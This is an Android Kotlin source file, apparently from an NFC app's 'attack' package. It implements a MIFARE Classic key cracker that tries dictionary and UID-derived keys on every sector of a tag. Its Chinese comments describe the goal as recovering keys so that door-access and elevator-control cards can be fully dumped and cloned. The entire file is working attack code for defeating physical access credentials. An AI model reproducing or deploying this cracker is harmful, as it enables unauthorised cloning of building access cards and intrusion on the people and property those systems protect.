package com.nfcgo.app.attack

import com.nfcgo.app.nfc.Crypto1
import com.nfcgo.app.nfc.hexToBytes
import com.nfcgo.app.nfc.toHex
import com.nfcgo.app.nfc.spacedHex

import android.nfc.Tag
import android.nfc.tech.MifareClassic
import java.util.concurrent.atomic.AtomicBoolean

/**
 * MIFARE Classic 密钥扫描：字典 + UID 派生 + 扇区全量枚举。
 *
 * 这是“万能卡”路线上真正能落地的部分：大量门禁 / 梯控系统仍在使用
 * 出厂默认密钥或 UID 派生密钥，扫描命中后即可完整转储并克隆。
 */
object KeyCracker {

    val cancelFlag = AtomicBoolean(false)

    data class SectorKey(val sector: Int, val keyA: String? = null, val keyB: String? = null)

    data class Result(
        val uidHex: String,
        val sectors: Int,
        val keys: List<SectorKey>,
        val tried: Int,
        val elapsedMs: Long,
    ) {
        val foundCount: Int get() = keys.count { it.keyA != null || it.keyB != null }
        val universal: Boolean get() = foundCount >= sectors
    }

    fun cancel() {
        cancelFlag.set(true)
    }

    fun crack(
        tag: Tag,
        onLog: (String) -> Unit = {},
        onProgress: ((Int, Int) -> Unit)? = null,
    ): Result {
        cancelFlag.set(false)
        val mf = MifareClassic.get(tag) ?: error("目标不是 MIFARE Classic 标签")
        val uid = tag.id.toHex()
        val candidates = KeyVault.candidates(uid).map { it.hexToBytes() }
        val started = System.currentTimeMillis()

        mf.connect()
        mf.timeout = 5000
        var tried = 0
        val found = mutableListOf<SectorKey>()

        try {
            for (s in 0 until mf.sectorCount) {
                if (cancelFlag.get()) break
                var keyA: String? = null
                var keyB: String? = null

                for (k in candidates) {
                    if (cancelFlag.get()) break
                    tried++
                    if (runCatching { mf.authenticateSectorWithKeyA(s, k) }.getOrDefault(false)) {
                        keyA = k.toHex()
                        break
                    }
                }
                if (keyA == null) {
                    for (k in candidates) {
                        if (cancelFlag.get()) break
                        tried++
                        if (runCatching { mf.authenticateSectorWithKeyB(s, k) }.getOrDefault(false)) {
                            keyB = k.toHex()
                            break
                        }
                    }
                }
                if (keyA != null || keyB != null) {
                    found += SectorKey(s, keyA, keyB)
                    onLog("扇区 $s 命中：${keyA?.let { "KeyA $it" } ?: "KeyB $keyB"}")
                }
                onProgress?.invoke(s + 1, mf.sectorCount)
            }
        } finally {
            runCatching { mf.close() }
        }

        val result = Result(
            uidHex = uid,
            sectors = mf.sectorCount,
            keys = found,
            tried = tried,
            elapsedMs = System.currentTimeMillis() - started,
        )
        onLog(
            if (result.universal) "全卡密钥已恢复：${result.foundCount}/${result.sectors} 扇区可写入"
            else "命中 ${result.foundCount}/${result.sectors} 个扇区，合计尝试 $tried 次",
        )
        return result
    }
}
